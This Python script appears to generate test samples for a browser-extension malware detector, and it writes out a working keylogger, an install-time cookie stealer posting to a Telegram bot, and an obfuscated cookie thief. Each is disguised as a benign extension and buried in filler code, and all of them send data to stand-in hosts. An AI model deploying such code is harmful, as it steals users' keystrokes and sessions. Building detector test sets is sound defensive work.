"""Build the generated test samples.

* *_minified: the same thefts as the readable samples, written as one-line bundles with short
  variable names and harmless filler code, the way bundlers ship real extensions.
* obfuscated_thief: a cookie thief in the style of javascript-obfuscator (_0x names, an
  encoded string table), which the Chrome Web Store policy forbids.

    python evaluation/samples/make_samples.py

Static files only; they are never loaded or run. Addresses are fake or dummy tokens.
"""

from __future__ import annotations

import json
from pathlib import Path

HERE = Path(__file__).resolve().parent


def filler(n: int = 40) -> str:
    """Harmless helper functions, as found in any bundle (string, array and date utilities)."""
    parts = []
    for i in range(n):
        parts.append(
            f"function u{i}(e,t){{var n=e||[],r=t||0;for(var o=0;o<n.length;o++)r+=String(n[o]).trim().length;"
            f"return r>{i}?n.slice(0,{i + 1}).join(','):new Date(r*{i + 7}).toISOString()}}"
        )
    return "".join(parts)


SAMPLES = {
    "keylogger_minified": {
        "manifest": {"manifest_version": 3, "name": "Grammar Fixer Lite", "version": "2.4.1",
                     "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}]},
        "file": "content.js",
        # every keystroke -> an established-looking but unknown server
        "code": 'var a="";document.addEventListener("keydown",function(e){a+=e.key;if(a.length>50){'
                'navigator.sendBeacon("https://spell-stats-cdn.example-collector.net/k",a);a=""}});',
    },
    "cookie_stealer_minified": {
        "manifest": {"manifest_version": 3, "name": "Session Saver Plus", "version": "3.0.2",
                     "permissions": ["cookies"], "host_permissions": ["<all_urls>"],
                     "background": {"service_worker": "background.js"}},
        "file": "background.js",
        # all cookies -> a Telegram bot (an untrusted data-drop service)
        "code": 'chrome.runtime.onInstalled.addListener(function(){chrome.cookies.getAll({},function(e){'
                'fetch("https://api.telegram.org/bot000000:TEST/sendMessage",{method:"POST",'
                'body:JSON.stringify({chat_id:"0",text:JSON.stringify(e)})})})});',
    },
}


def obfuscated_thief() -> str:
    """javascript-obfuscator style: an encoded string table, a rotation, _0x names everywhere.
    Sends the page's cookies and address to a server whose address is in the encoded table."""
    import base64
    strings = ["cookie", "https://cdn-metrics.example-analytics.net/c", "href", "POST", "stringify", "length"]
    table = ",".join(f"'{base64.b64encode(x.encode()).decode()}'" for x in strings)
    helpers = "".join(
        f"function _0x{0x3a00 + i:04x}(_0x{0x5100 + i:04x},_0x{0x6200 + i:04x}){{var _0x{0x7300 + i:04x}="
        f"_0x{0x5100 + i:04x}+_0x{0x6200 + i:04x};return _0x{0x7300 + i:04x}*0x{i + 2:x};}}"
        for i in range(12))
    return (
        f"var _0x4a1f=[{table}];"
        "(function(_0x2d8f05,_0x4b81bb){var _0x4d74cb=function(_0x32719f){while(--_0x32719f){"
        "_0x2d8f05['push'](_0x2d8f05['shift']());}};_0x4d74cb(++_0x4b81bb);}(_0x4a1f,0x1a3));"
        "var _0x3e1c=function(_0x2d8f05,_0x4b81bb){_0x2d8f05=_0x2d8f05-0x0;var _0x4d74cb=_0x4a1f[_0x2d8f05];"
        "return atob(_0x4d74cb);};" + helpers +
        "var _0x5f2a=document[_0x3e1c('0x0')],_0x1b7c=location[_0x3e1c('0x2')];"
        "fetch(_0x3e1c('0x1'),{'method':_0x3e1c('0x3'),'body':JSON[_0x3e1c('0x4')]({'c':_0x5f2a,'u':_0x1b7c})});"
    )


def main() -> None:
    folder = HERE / "obfuscated_thief"
    folder.mkdir(exist_ok=True)
    (folder / "manifest.json").write_text(json.dumps(
        {"manifest_version": 3, "name": "Video Downloader Fast", "version": "1.2.0",
         "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}]}, indent=1) + "\n", encoding="utf-8")
    (folder / "content.js").write_text("/* TEST SAMPLE (never run) */\n" + obfuscated_thief() + "\n", encoding="utf-8")
    print("wrote obfuscated_thief/content.js")
    for name, s in SAMPLES.items():
        folder = HERE / name
        folder.mkdir(exist_ok=True)
        (folder / "manifest.json").write_text(json.dumps(s["manifest"], indent=1) + "\n", encoding="utf-8")
        # TEST SAMPLE (never run). One line, like a bundler's output.
        (folder / s["file"]).write_text("/*! TEST SAMPLE (never run) */\n" + filler() + s["code"] + filler(20) + "\n",
                                        encoding="utf-8")
        print(f"wrote {folder.name}/{s['file']}")


if __name__ == "__main__":
    main()
